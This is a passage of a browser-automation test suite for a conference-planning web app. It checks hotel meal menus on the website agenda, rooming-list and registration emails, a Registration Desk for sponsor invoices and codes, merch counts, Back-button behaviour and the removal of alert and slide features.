    let tl = 0; while (tl++ < 20 && !(gridRow('lunch@wed') || {}).desc) await s.page.waitForTimeout(1000);
    expect(['mon', 'wed', 'thu'].every(d => (gridRow('lunch@' + d) || {}).desc === 'Enjoy lunch on your own near the hotel.'), 'lunch on your own did not get the General Sessions lunch description: ' + JSON.stringify(gridRow('lunch@wed')));
    expect(!((nola().grid || {}).sessions || []).some(x => /@tue$/.test(x.id) && /^(Lunch|Break)$/.test(x.type)), 'a Tuesday lunch or break ticked On Website went on the grid too');
    expect(gsSes().length === 4 && !gsSes().some(x => 'menu' in x), 'General Sessions should be on the website with no menus yet: ' + JSON.stringify(gsSes()).slice(0, 300));
    await s.page.evaluate(() => { const hs = window.__hotelSpecs;
      hs.setServing('mon|breakfast', 'Hot Breakfast:\n\u2022 Buttermilk Biscuits \u2013 honey butter (V)\nScrambled Eggs (GF); Coffee - $5.50 per person\nContact Rosalyn at 504-555-1234\n(150) Fresh Fruit (VG)\nGuarantee: 150\nrosalyn@hotel.example');
      hs.setServing('tue|breakfast', 'Menu to be confirmed');
      hs.setServing('mon|reception', '(TBD) Hors d\u2019oeuvres \u2014 menu to be confirmed\nTBD');
      hs.setServing('mon|newcomer', 'Boxed Lunches:\nTurkey Club (DF)');
      hs.setServing('tue|am', 'Coffee and Tea\nGranola Bars (V) (N)');
      hs.setServing('wed|pm', 'Cookies\nLemonade'); });
    let tries = 0; while (tries++ < 20 && !(gridRow('breakfast@mon') || {}).menu) await s.page.waitForTimeout(1000);
    const bm = gridRow('breakfast@mon');
    expect(bm && bm.menu === 'Hot Breakfast:\nButtermilk Biscuits \u2013 honey butter (V)\nScrambled Eggs (GF)\nCoffee\nFresh Fruit (VG)',
      'the Monday breakfast menu is not one plain item a line, with no price, count or contact: ' + JSON.stringify(bm));
    expect(!('menu' in gridRow('breakfast@tue')) && !('menu' in gridRow('reception-mon@mon')) && !('menu' in gridRow('breakfast@wed')), 'a placeholder or empty menu reached the website');
    expect((gridRow('newcomer@mon') || {}).menu === 'Boxed Lunches:\nTurkey Club (DF)', 'the Newcomer Orientation lunch menu is missing: ' + JSON.stringify(gridRow('newcomer@mon')));
    expect((gridRow('break-pm@wed') || {}).menu === 'Cookies\nLemonade' && !('menu' in gridRow('break-am@wed')) && !('menu' in gridRow('lunch@wed')), 'the Wednesday afternoon break did not get its menu (CN-067): ' + JSON.stringify(gridRow('break-pm@wed')));
    expect(!((nola().grid || {}).sessions || []).some(x => 'menu' in x && !/^(breakfast|reception|newcomer|break-)/.test(x.id)), 'a menu went on a session that is not a meal');
    tries = 0; while (tries++ < 20 && !(gsSes()[1] || {}).menu) await s.page.waitForTimeout(1000);
    const g = gsSes();
    expect(g[1] && g[1].menu === 'Coffee and Tea\nGranola Bars (V) (N)' && !('menu' in g[0]) && !('menu' in g[2]) && !('menu' in g[3]),
      'the morning break did not get its menu, or another segment did: ' + JSON.stringify(g.map(x => [x.title, x.menu])));
    const all = JSON.stringify(s.store['feed-website-agenda']);
    expect(!/rosalyn|555-1234|\$5|Guarantee|to be confirmed/i.test(all), 'a contact, price, count or placeholder reached the website');
    /* clearing the box takes the menu off again */
    await s.page.evaluate(() => window.__hotelSpecs.setServing('tue|am', ''));
    tries = 0; while (tries++ < 20 && (gsSes()[1] || {}).menu) await s.page.waitForTimeout(1000);
    expect(gsSes()[1] && !('menu' in gsSes()[1]), 'an emptied menu stayed on the website');
    /* CN-067: a Tuesday break not ticked On Website goes on the week instead, at its running-order time, once */
    await s.page.evaluate(async () => { const db = await window.claude.use('db'); const d = (await db.doc('schedule/gs-nola').get()).data();
      d.items[3].web = false; await db.doc('schedule/gs-nola').set(d); });
    tries = 0; while (tries++ < 20 && !gridRow('break-pm@tue')) await s.page.waitForTimeout(1000);
    const tb = gridRow('break-pm@tue');
    expect(tb && tb.type === 'Break' && tb.title === 'Afternoon Break' && tb.date === '2027-01-12' && tb.start === '13:00' && tb.end === '13:20', 'an unticked Tuesday break did not reach the week at its time: ' + JSON.stringify(tb));
    expect(!gridRow('break-am@tue') && !gridRow('lunch@tue'), 'a ticked Tuesday break or lunch went on the week too');
    noErrors(s.errs); await s.close();
  });

  /* 26b. A standing item's own hours reach the website agenda and the resume (CN-012, Nov 23, 2026:
     the Workshop runs 1:30 to 5:00, not to the end of its 4:30 block) */
  await check('The Workshop\'s own hours reach the website agenda', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(3000);
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    const wk = () => ((((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).grid || {}).sessions || []).find(x => x.id === 'workshop@mon');
    const w0 = wk();
    expect(w0 && w0.start === '13:30' && w0.end === '16:30' && w0.type === 'Workshop', 'with no hours of its own the Workshop should follow its block, 13:30 to 16:30: ' + JSON.stringify(w0));
    await s.page.evaluate(() => setEdit('workshop', { tStart: '13:30', tEnd: '17:00' }));
    let tries = 0; while (tries++ < 20 && !(wk() && wk().end === '17:00')) await s.page.waitForTimeout(1000);
    const w1 = wk();
    expect(w1 && w1.start === '13:30' && w1.end === '17:00', 'the Workshop\'s own end time did not reach the website agenda: ' + JSON.stringify(w1));
    const rf = await s.page.evaluate(() => (window.__resumeFunctions().functions || []).find(f => f.sid === 'workshop'));
    expect(rf && rf.start === 13 * 60 + 30 && rf.end === 17 * 60, 'the resume feed does not carry the Workshop\'s own hours: ' + JSON.stringify(rf && { start: rf.start, end: rf.end }));
    const bf = await s.page.evaluate(() => (window.__resumeFunctions().functions || []).find(f => f.sid === 'breakfast'));
    expect(!bf || (bf.start === 7 * 60 + 30 && bf.end === 9 * 60), 'breakfast lost its 7:30 to 9:00: ' + JSON.stringify(bf && { start: bf.start, end: bf.end }));
    /* retyping Ends: a box emptied mid-typing is not a change, and the resume does not ask about it (Jonna, Nov 23) */
    await s.page.evaluate(() => { window.__tiCalls = []; const i = timeInput('17:00', v => { window.__tiCalls.push(v); setEdit('workshop', { tEnd: v }); });
      i.id = 'test-ends'; document.body.appendChild(i); });
    await s.page.focus('#test-ends');
    await s.page.evaluate(() => { const i = document.getElementById('test-ends'); i.value = ''; i.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(3000);
    let mid = await s.page.evaluate(() => ({ calls: window.__tiCalls, end: ((window.__resumeFunctions().functions || []).find(f => f.sid === 'workshop') || {}).end, prompt: !!document.getElementById('hq-rzprompt') }));
    expect(!mid.calls.length && mid.end === 17 * 60 && !mid.prompt, 'emptying the box while typing changed the Workshop or asked about the resume: ' + JSON.stringify(mid));
    await s.page.evaluate(() => { const i = document.getElementById('test-ends'); i.value = '17:00'; i.dispatchEvent(new Event('change', { bubbles: true })); i.blur(); });
    await s.page.waitForTimeout(2000);
    mid = await s.page.evaluate(() => ({ calls: window.__tiCalls, end: ((window.__resumeFunctions().functions || []).find(f => f.sid === 'workshop') || {}).end, prompt: !!document.getElementById('hq-rzprompt') }));
    expect(!mid.calls.length && mid.end === 17 * 60 && !mid.prompt, 'typing 5:00 back changed something or the resume asked: ' + JSON.stringify(mid));
    /* emptied and left empty: that is a real change, made when you leave the box */
    await s.page.focus('#test-ends');
    await s.page.evaluate(() => { const i = document.getElementById('test-ends'); i.value = ''; i.dispatchEvent(new Event('change', { bubbles: true })); i.blur(); });
    await s.page.waitForTimeout(1500);
    mid = await s.page.evaluate(() => ({ calls: window.__tiCalls, end: ((window.__resumeFunctions().functions || []).find(f => f.sid === 'workshop') || {}).end }));
    expect(mid.calls.length === 1 && mid.calls[0] === null && mid.end === 16 * 60 + 30, 'leaving the box empty did not clear the end time: ' + JSON.stringify(mid));
    /* back to 5:00 */
    await s.page.evaluate(() => setEdit('workshop', { tEnd: '17:00' }));
    noErrors(s.errs); await s.close();
  });

  /* 27. The MISMO team: Bernie only registers; the rooming list goes to Ros once every date is in (Jonna, Nov 18) */
  await check('MISMO team: Bernie registers, Ros gets the rooming list', async () => {
    const store = { resume: { docs: { 'resume/slc': { details: { hotelName: 'Sample Hotel' } } } },
      'team-travel': { docs: { 'team-travel/slc': { order: ['a', 'b', 'c', 'd'], ppl: {
        a: { n: 'Ann Staff', e: 'ann@example.org', role: 'staff', arr: '2027-06-06', dep: '2027-06-10' },
        b: { n: 'Bob Staff', e: 'bob@example.org', role: 'staff' },
        c: { n: 'Cal Mba', e: 'cal@example.org', role: 'mba', arr: '2027-06-07', dep: '2027-06-09' },
        d: { n: 'Dee Speaker', e: 'dee@example.org', role: 'speaker', arr: '2027-06-07', dep: '2027-06-09' } } } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2000);
    await s.page.evaluate(() => { const p = document.getElementById('venue-pick'); p.value = 'slc'; p.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(4000);
    const open_ = () => s.page.evaluate(() => { const c = [...document.querySelectorAll('.psec')].find(c => /MISMO Team/.test(c.querySelector('.psec-hd').textContent)); c.querySelector('.psec-hd').click(); });
    await open_(); await s.page.waitForTimeout(2000);
    const btn = re => s.page.evaluate(re => { const b = [...document.querySelectorAll('.tt-acts .btn')].find(b => new RegExp(re).test(b.textContent)); return b ? { t: b.textContent, d: b.disabled } : null; }, re);
    const press = async re => { for (let i = 0; i < 2; i++) { await s.page.evaluate(re => [...document.querySelectorAll('.tt-acts .btn')].find(b => new RegExp(re).test(b.textContent)).click(), re); await s.page.waitForTimeout(600); } await s.page.waitForTimeout(2000); };
    const q = () => (((s.store['feed-speaker-email'] || {}).doc || {}).requests || []);
    expect(/Send to Bernie \(3 Checked\)/.test((await btn('Send to Bernie')).t), 'the team and MBA should start checked for Bernie, a speaker should not: ' + (await btn('Send to Bernie')).t);
    const grps = await s.page.evaluate(() => [...document.querySelectorAll('.tt-grp')].map(g => g.textContent));
    expect(grps.some(g => /^MBA/.test(g)) && grps.some(g => /^Speakers/.test(g)), 'the MBA and Speakers sections are missing: ' + JSON.stringify(grps));
    const ros0 = await btn('Ros');
    expect(ros0 && ros0.d && /1 Still Need Dates/.test(ros0.t), 'the rooming list should wait until everyone has dates: ' + JSON.stringify(ros0));
    await press('Bernie');
    const bern = q().find(r => r.to === 'bjordan@mba.org');
    const bt = bern ? bern.html.replace(/<[^>]+>/g, ' ') : '';
    expect(bern && /Please register/.test(bt) && /Ann Staff/.test(bt) && /Bob Staff/.test(bt) && !/Arrives|Departs|rooming list for the/i.test(bt) && !/Here is the MISMO team going/.test(bt) && !/Hotel rooms are not needed/.test(bt) && !/Dee Speaker/.test(bt) && /Cal Mba/.test(bt),
      'Bernie\'s email should be registration only: ' + bt.slice(0, 400));
    await s.page.evaluate(async () => { const db = await window.claude.use('db'); const d = (await db.doc('team-travel/slc').get()).data(); d.ppl.b.arr = '2027-06-07'; d.ppl.b.dep = '2027-06-10'; await db.doc('team-travel/slc').set(d); });
    await s.page.waitForTimeout(2500); await s.page.reload(); await s.page.waitForTimeout(4000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => { const p = document.getElementById('venue-pick'); p.value = 'slc'; p.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(3500); await open_(); await s.page.waitForTimeout(2000);
    const ros1 = await btn('Ros');
    expect(ros1 && !ros1.d && /Send the Rooming List to Ros/.test(ros1.t), 'the rooming list did not open up once every date was in: ' + JSON.stringify(ros1));
    await press('Ros');
    const ros = q().find(r => r.to === 'rmilliken@mba.org');
    const rt = ros ? ros.html.replace(/<[^>]+>/g, ' ') : '';
    expect(ros && /Hi Ros/.test(rt) && /Ann Staff/.test(rt) && /Bob Staff/.test(rt) && /Arrives/.test(rt) && /Rooms needed each night/.test(rt) && /Sample Hotel/.test(rt) && /jcritchley@mismo\.org/.test(ros.cc)
      && /MISMO Team \(2\)/.test(rt) && /MBA \(1\)/.test(rt) && /Speakers \(1\)/.test(rt) && rt.indexOf('MISMO Team (2)') < rt.indexOf('MBA (1)') && rt.indexOf('MBA (1)') < rt.indexOf('Speakers (1)'),
      'the rooming list to Ros is not right: ' + rt.slice(0, 500));
    expect(/Rooming List Sent to Ros/.test((await btn('Ros')).t), 'the rooming list was not marked sent');
    noErrors(s.errs); await s.close();
  });

  /* 28. The Trunk's MISMO Merch: Amy's items with cost each; Bernie fills in how many (Amy, Nov 18) */
  await check('Trunk MISMO Merch: Bernie fills in how many, totals follow', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => window.__hqGo('trunk')); await s.page.waitForTimeout(3000);
    const rows = s.page.locator('#tkp-floor .tkl-row[data-s="swag"]');
    expect(await rows.count() === 11, 'the MISMO Merch list should start with Amy\'s 11 items: ' + await rows.count());
    expect(/11 still need a count/.test(await s.page.locator('#tkl-swag').textContent()), 'the heading should say every item needs a count');
    await rows.first().locator('.tkq button').nth(1).click(); await rows.first().locator('.tkq button').nth(1).click(); await s.page.waitForTimeout(1500);
    expect(/\$210\.00/.test(await rows.first().textContent()) && /10 still need a count · Total \$210\.00/.test(await s.page.locator('#tkl-swag').textContent()), 'the line and list totals did not follow the count');
    const st = s.store.trunk && s.store.trunk.docs && s.store.trunk.docs['trunk/standing'];
    expect(st && st.swag && st.swag[0].q === '2' && st.swag[0].c === '105.00' && st.swag[0].n === 'Navy', 'the count was not saved with the item: ' + JSON.stringify(st && st.swag && st.swag[0]));
    noErrors(s.errs); await s.close();
  });

  /* 29. Adding someone already on People uses their record instead of a second one (Jonna, Nov 18) */
  await check('Adding someone already on People does not duplicate them', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(3000);
    const r = await s.page.evaluate(() => { const id0 = window.__people.add({ n: 'Kevin Cuff', e: 'kevin.cuff@example.gov' });
      const id = window.__people.add({ n: 'Kevin  Cuff', c: 'MA Regulator' });
      const id2 = window.__people.add({ n: 'K Cuff', e: 'Kevin.Cuff@example.gov' });
      return { id, id2, n: window.__people.all().filter(p => /cuff/i.test(p.n)).length, c: (window.__people.all().find(p => p.i === 'kevin-cuff') || {}).c }; });
    expect(r.id === 'kevin-cuff' && r.id2 === 'kevin-cuff' && r.n === 1 && r.c === 'MA Regulator', 'a second Kevin Cuff was made, or the company was not filled in: ' + JSON.stringify(r));
    const r2 = await s.page.evaluate(() => ({ id: window.__people.add({ n: 'Brand New Person', c: 'Co' }), n: window.__people.all().length }));
    expect(r2.id === 'brand-new-person', 'someone new was not added: ' + JSON.stringify(r2));
    noErrors(s.errs); await s.close();
  });

  /* 21. Headshots download for the event app, from the person's panel */
  await check('A headshot downloads from the panel as a JPG', async () => {
    const s = await open(opts({}));
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/pat-shot').set({ i: 'pat-shot', n: 'Pat Shot', e: 'pat@example.org', st: { nola: { on: true, role: 'speaker', steps: {} } } });
      localStorage.setItem('hq.people.v2', '1'); localStorage.setItem('hq.people.v2per', '0'); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(async () => { const c = document.createElement('canvas'); c.width = 40; c.height = 50; c.getContext('2d').fillRect(0, 0, 40, 50);
      const b = await new Promise(r => c.toBlob(r, 'image/png')); await window.__hqHeadshots.set('pat-shot', new File([b], 'x.png', { type: 'image/png' })); });
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2500);
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Pat Shot/.test(r.innerText)).click());
    await s.page.waitForTimeout(1500);
    const [dl] = await Promise.all([s.page.waitForEvent('download', { timeout: 8000 }).catch(() => null),
      s.page.evaluate(() => { const b = [...document.querySelectorAll('#hq-pane .v2-acts button')].find(x => x.textContent === 'Download'); if (b) b.click(); return !!b; })]);
    expect(dl && dl.suggestedFilename() === 'Pat-Shot.jpg', 'the headshot did not download from the panel as Pat-Shot.jpg: ' + (dl && dl.suggestedFilename()));
    noErrors(s.errs); await s.close();
  });

  /* 30. The Registration Desk: Bernie's registrations in one place (Jonna, Nov 19) */
  await check('The Registration Desk gathers Bernie\'s work and saves it', async () => {
    const store = { resume: { docs: { 'resume/slc': { details: { hotelName: 'Sample Hotel' } } } },
      'team-travel': { docs: { 'team-travel/slc': { order: ['a', 'c'], ppl: {
        a: { n: 'Ann Staff', e: 'ann@example.org', role: 'staff' }, c: { n: 'Dee Speaker', e: 'dee@example.org', role: 'speaker' } } } } },
      applications: { docs: {
        'app-1': { appNo: 'AN1', event: 'Spring 2027', status: 'Approved', company: 'Northwind Lending', contactName: 'Avery Test', contactEmail: 'avery@example.org', opportunity: 'Breakfast Sponsor' },
        'app-2': { appNo: 'AN2', event: 'Spring 2027', status: 'Pending Payment', company: 'Contoso Mortgage', contactName: 'Blake Test', contactEmail: 'blake@example.org', invoiceNumber: '990102', invoiceDate: '2026-09-01', compCode: 'CON27', numComps: 4 },
        'app-3': { appNo: 'AN3', event: 'Winter 2027', status: 'Approved', company: 'Elsewhere Co', contactEmail: 'x@example.org' },
        'app-4': { appNo: 'AN4', event: 'Spring 2027', status: 'Paid', company: 'Fabrikam Data', contactEmail: 'f@example.org', invoiceNumber: '990200', invoiceDate: '2026-08-01', compCode: 'FAB27', numComps: 2, paymentReceivedDate: '2026-08-20' } } } };
    const s = await open(opts({ store, hash: '?desk' }));
    /* someone not on the Desk's list sees the note, not the work */
    await s.page.evaluate(() => window.__hqGo('desk')); await s.page.waitForTimeout(800);
    expect(await s.page.evaluate(() => !!document.querySelector('#app-desk .dk-gate') && document.querySelector('#app-desk .ws-body').hidden), 'someone other than Bernie, Jonna, Amy or Kelly got into the Desk');
    await s.page.evaluate(() => { window.ResourcesSession.current = () => ({ email: 'bjordan@mba.org', name: 'Bernardo Jordan' }); });
    await s.page.evaluate(() => { const p = document.getElementById('venue-pick'); p.value = 'slc'; p.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(2500);
    await s.page.evaluate(() => window.__people.add({ n: 'Sam Speaker', e: 'sam@example.org', t: 'CTO', c: 'Acme Lending' }));
    await s.page.waitForTimeout(1200);
    await s.page.evaluate(() => { window.__deskView.refresh(); window.__hqGo('desk'); }); await s.page.waitForTimeout(2500);
    const look = await s.page.evaluate(() => ({ title: document.title, nav: [...document.querySelectorAll('.hq nav button')].filter(b => getComputedStyle(b).display !== 'none').map(b => b.dataset.hq),
      champ: document.getElementById('rg-champ').closest('#app-desk') !== null, spon: document.getElementById('dk-spon').innerText, spk: document.getElementById('dk-spk').innerText, team: document.getElementById('dk-team').innerText }));
    expect(look.title === 'Registration Desk' && look.nav.join() === 'desk,trunk', 'Desk mode should show only the Desk and The Trunk: ' + JSON.stringify(look.nav));
    expect(look.champ, 'the Champion Codes list did not move onto the Desk');
    expect(/Northwind Lending/.test(look.spon) && /Contoso Mortgage/.test(look.spon) && !/Elsewhere Co/.test(look.spon) && /Raise the Invoice/i.test(look.spon) && /Time to Chase/i.test(look.spon),
      'the Desk\'s sponsors are not this summit\'s, or the invoice and chase are not flagged: ' + look.spon.slice(0, 400));
    expect(/Sam Speaker/.test(look.spk) && /Ann Staff/.test(look.team) && !/Dee Speaker/.test(look.team), 'speakers or the MISMO team are not right on the Desk');
    expect(!/Fabrikam/.test(look.spon), 'a paid sponsor whose code was already on the portal record still shows as to do');
    /* Registered on the Desk is the same mark People makes */
    await s.page.evaluate(() => [...document.querySelectorAll('#dk-spk button')].find(b => b.textContent === 'Registered').click()); await s.page.waitForTimeout(1500);
    expect(await s.page.evaluate(() => { const p = window.__desk.speakers().find(x => x.n === 'Sam Speaker'); return !!(p && p.reg); }), 'Registered on the Desk did not mark the speaker registered');
    await s.page.evaluate(() => [...document.querySelectorAll('#dk-team button')].find(b => b.textContent === 'Registered').click()); await s.page.waitForTimeout(2000);
    expect(await s.page.evaluate(() => !!(window.__desk.team().find(x => x.n === 'Ann Staff') || {}).reg), 'Registered on the Desk did not mark the team member registered');
    /* the invoice and code go to the feed the portal reads; the code email goes to Jonna in Test */
    await s.page.evaluate(async () => { const inp = [...document.querySelectorAll('#dk-spon tbody tr')].find(r => /Northwind/.test(r.innerText)).querySelectorAll('input');
      inp[0].value = '991234'; inp[0].dispatchEvent(new Event('change')); });
    await s.page.waitForTimeout(1500);
    await s.page.evaluate(async () => { const inp = [...document.querySelectorAll('#dk-spon tbody tr')].find(r => /Northwind/.test(r.innerText)).querySelectorAll('input');
      inp[2].value = 'NWL27'; inp[2].dispatchEvent(new Event('change')); });
    await s.page.waitForTimeout(1500);
    await s.page.evaluate(async () => { const inp = [...document.querySelectorAll('#dk-spon tbody tr')].find(r => /Northwind/.test(r.innerText)).querySelectorAll('input');
      inp[3].value = '6'; inp[3].dispatchEvent(new Event('change')); });
    await s.page.waitForTimeout(1500);
    const ent = ((s.store['feed-desk-sponsor'] || {}).doc || {}).entries || {};
    expect(ent['app-1'] && ent['app-1'].invoiceNumber === '991234' && ent['app-1'].invoiceDate && ent['app-1'].compCode === 'NWL27' && ent['app-1'].numComps === '6' && ent['app-1'].appNo === 'AN1',
      'the invoice and code did not reach feeds/desk-sponsor: ' + JSON.stringify(ent));
    await s.page.evaluate(() => [...document.querySelectorAll('#dk-spon tbody tr')].find(r => /Northwind/.test(r.innerText)).querySelector('button.dk-btn:not(.ghost)').click());
    await s.page.waitForTimeout(800);
    await s.page.evaluate(() => document.querySelector('.hq-replace .yes').click()); await s.page.waitForTimeout(2000);
    const q = (((s.store['feed-speaker-email'] || {}).doc || {}).requests || []).filter(r => /^dk-/.test(r.id));
    const m = q[q.length - 1] || {};
    expect(m.to === 'jcritchley@mismo.org' && /^\[Test\]/.test(m.subject) && /NWL27/.test(m.html) && /avery@example\.org/.test(m.html) && /6 complimentary/.test(m.html.replace(/<[^>]+>/g, ' ')),
      'the sponsor code email did not go to Jonna as a test with the code: ' + JSON.stringify({ to: m.to, subject: m.subject }));
    const ent2 = ((s.store['feed-desk-sponsor'] || {}).doc || {}).entries || {};
    expect(ent2['app-1'] && ent2['app-1'].codeSentAt, 'the code email was not recorded as sent');
    await s.page.evaluate(() => [...document.querySelectorAll('#dk-spon button')].find(b => b.textContent === 'Log a Follow-Up').click()); await s.page.waitForTimeout(1500);
    const ent3 = ((s.store['feed-desk-sponsor'] || {}).doc || {}).entries || {};
    expect(ent3['app-2'] && (ent3['app-2'].followUps || []).length === 1, 'Log a Follow-Up was not recorded');
    /* Nov 19: paid another way (an MBA ACH payment, a credit memo), only on Pending Payment */
    await s.page.evaluate(() => [...document.querySelectorAll('#dk-spon .dk-seg button')].find(b => /^Everyone/.test(b.textContent)).click()); await s.page.waitForTimeout(600);
    expect(await s.page.evaluate(() => { const rows = [...document.querySelectorAll('#dk-spon tbody tr')]; const c = rows.find(r => /Contoso/.test(r.innerText)), n = rows.find(r => /Northwind/.test(r.innerText)); return !!(c && c.querySelector('details.dk-paid')) && !(n && n.querySelector('details.dk-paid')); }), 'Paid Another Way should show only on Pending Payment sponsors');
    await s.page.evaluate(() => { const r = [...document.querySelectorAll('#dk-spon tbody tr')].find(x => /Contoso/.test(x.innerText)); const d = r.querySelector('details.dk-paid'); d.open = true;
      const i = d.querySelectorAll('input'); i[0].value = '2026-11-18'; i[1].value = '27000'; [...d.querySelectorAll('button')].find(b => b.textContent === 'Mark Paid').click(); });
    await s.page.waitForTimeout(500); await s.page.evaluate(() => document.querySelector('.hq-replace .yes').click()); await s.page.waitForTimeout(1500);
    const ent4 = ((s.store['feed-desk-sponsor'] || {}).doc || {}).entries || {};
    expect(ent4['app-2'] && ent4['app-2'].paymentReceivedDate === '2026-11-18' && ent4['app-2'].amountPaid === 27000 && ent4['app-2'].at, 'the paid date did not reach feeds/desk-sponsor: ' + JSON.stringify(ent4['app-2']));
    /* on Registration the champion list is read-only again */
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(1200);
    expect(await s.page.evaluate(() => document.getElementById('rg-champ').closest('#app-reg') !== null && /Registration Desk/.test(document.getElementById('rg-champ').innerText)), 'Champion Codes did not go back to Registration, read-only');
    noErrors(s.errs); await s.close();
  });

  /* 31. The browser's Back button: it closes what is open, then goes to the last page you were on (Jonna, Nov 25) */
  await check('Back button: closes the panel, then returns to the last page', async () => {
    const s = await open(opts());
    const state = () => s.page.evaluate(() => ({
      tab: (document.querySelector('.hq nav button[data-hq][aria-current]') || {}).dataset?.hq || '',
      pane: document.body.classList.contains('paneon'), helper: !!window.MismoBack }));
    expect((await state()).helper, 'the shared Back helper (/assets/back.js) did not load');
    const go = async tab => { await s.page.click('.hq nav button[data-hq="' + tab + '"]'); await s.page.waitForTimeout(1500); };
    const back = async () => { await s.page.evaluate(() => history.back()); await s.page.waitForTimeout(1200); };
    const start = (await state()).tab;
    await go('grid'); await go('gs'); await go('specs');
    let st = await state(); expect(st.tab === 'specs', 'Hotel Specs did not open: ' + JSON.stringify(st));
    await back(); st = await state(); expect(st.tab === 'gs', 'Back from Hotel Specs should land on General Sessions: ' + JSON.stringify(st));
    await back(); st = await state(); expect(st.tab === 'grid', 'Back again should land on the Schedule: ' + JSON.stringify(st));
    await s.page.evaluate(() => history.forward()); await s.page.waitForTimeout(1200);
    st = await state(); expect(st.tab === 'gs', 'Forward should go back to General Sessions: ' + JSON.stringify(st));
    await back(); await back(); st = await state(); expect(st.tab === start, 'Back to where the page opened (' + start + '): ' + JSON.stringify(st));
    /* Help in the foot of the menu is a page too (CN-033): Schedule, Help, Back, Forward */
    const helpOn = () => s.page.evaluate(() => ({ help: !document.getElementById('app-help').hidden,
      cur: document.getElementById('help-btn').hasAttribute('aria-current'),
      tab: (document.querySelector('.hq nav button[data-hq][aria-current]') || {}).dataset?.hq || '' }));
    await go('grid');
    await s.page.click('#help-btn'); await s.page.waitForTimeout(1500);
    let h = await helpOn(); expect(h.help && h.cur, 'Help did not open: ' + JSON.stringify(h));
    await back(); h = await helpOn(); expect(!h.help && h.tab === 'grid', 'Back from Help should land on the Schedule: ' + JSON.stringify(h));
    await s.page.evaluate(() => history.forward()); await s.page.waitForTimeout(1200);
    h = await helpOn(); expect(h.help && h.cur, 'Forward should go back to Help: ' + JSON.stringify(h));
    await back(); await back(); st = await state(); expect(st.tab === start, 'Back past the Schedule to where the page opened (' + start + '): ' + JSON.stringify(st));
    /* a panel: Back closes it first and stays on the page */
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/pat-back').set({ i: 'pat-back', n: 'Pat Back', e: 'pat@example.org', h: ['26f'], st: { nola: { r: ['speaker'] } } }); });
    await go('people'); await s.page.waitForTimeout(1500);
    const row = await s.page.$('#app-people .v2-table tbody tr');
    expect(row, 'People has no rows to open');
    await row.click(); await s.page.waitForTimeout(1500);
    expect((await state()).pane, 'a person did not open in the right-hand panel');
    await back(); st = await state();
    expect(!st.pane && st.tab === 'people', 'Back should close the panel and stay on People: ' + JSON.stringify(st));
    await back(); st = await state(); expect(st.tab === start, 'Back after the panel should go to the page before People: ' + JSON.stringify(st));
    /* closing the panel with its X doesn't leave a step behind */
    await go('people'); await (await s.page.$('#app-people .v2-table tbody tr')).click(); await s.page.waitForTimeout(1500);
    await s.page.click('#hq-pane .pane-x'); await s.page.waitForTimeout(800);
    expect(!(await state()).pane, 'the X did not close the panel');
    await back(); st = await state(); expect(st.tab === start, 'after closing the panel with X, Back should go straight to the page before: ' + JSON.stringify(st));
    noErrors(s.errs); await s.close();
  });

  /* 32. MyMISMO alerts and slides moved to MISMO Media (CN-065, Nov 27, 2026): no alert or slides parts
     anywhere, the alert routes never called, the slides feed never written, and what was kept left alone */
  const openWifi = async s => {
    await s.page.evaluate(() => window.__hqGo('resume')); await s.page.waitForTimeout(1500);
    if (!(await s.page.$('#hq-pane #mm-wf-network'))) await s.page.evaluate(() => window.__pane.open('rz:wifi'));
    await s.page.waitForTimeout(600);
  };
  await check('MyMISMO: alerts and slides are gone from the page, the old records kept', async () => {
    const calls = [];
    const alerts = { docs: { 'mymismo-alerts/nola': { list: [{ id: 'Aold', title: 'Room Change', body: 'Moved.', session: '', at: '2026-10-30T15:00:00.000Z', by: 'jcritchley@mismo.org', sent: 2, failed: 0 }] } } };
    const slides = { docs: { 'mymismo-slides/nola': { sessions: { x1: [{ id: 'old1', name: 'Deck.pdf', type: 'application/pdf', size: 10, file: 'data/slide-old1.json', parts: 1 }] } } } };
    const s = await open(opts({ store: { 'mymismo-alerts': JSON.parse(JSON.stringify(alerts)), 'mymismo-slides': JSON.parse(JSON.stringify(slides)) },
      mymismo: async r => { calls.push(r.request().url()); return r.fulfill({ status: 404, contentType: 'application/json', body: '{}' }); } }));
    await s.page.evaluate(() => { window.confirm = () => true; });
    await openWifi(s);
    for (const sel of ['#mm-alert', '#mm-sent', '#mm-send', '#mm-slides', 'input[data-up]', '.mm-phone'])
      expect(!(await s.page.$(sel)), sel + ' is still on the page');
    const api = await s.page.evaluate(() => Object.keys(window.__mymismo));
    expect(!api.includes('publish') && !api.includes('ready') && !api.includes('draft'), 'the alert or slides code is still there: ' + api.join());
    /* a change (the Wi-Fi) does not bring the slides feed back */
    await s.page.fill('#mm-wf-network', 'MISMO Summit'); await s.page.$eval('#mm-wf-network', n => n.dispatchEvent(new Event('change', { bubbles: true }))); await s.page.waitForTimeout(2500);
    expect(!s.puts.includes('feed-mymismo-slides') && !('feed-mymismo-slides' in s.store), 'the slides feed was written');
    expect(!calls.some(u => /\/mymismo\/push\//.test(u)), 'the alert routes were called: ' + calls.join(' '));
    expect(!s.puts.includes('mymismo-alerts') && !s.puts.includes('mymismo-slides'), 'the kept alerts or slide lists were rewritten');
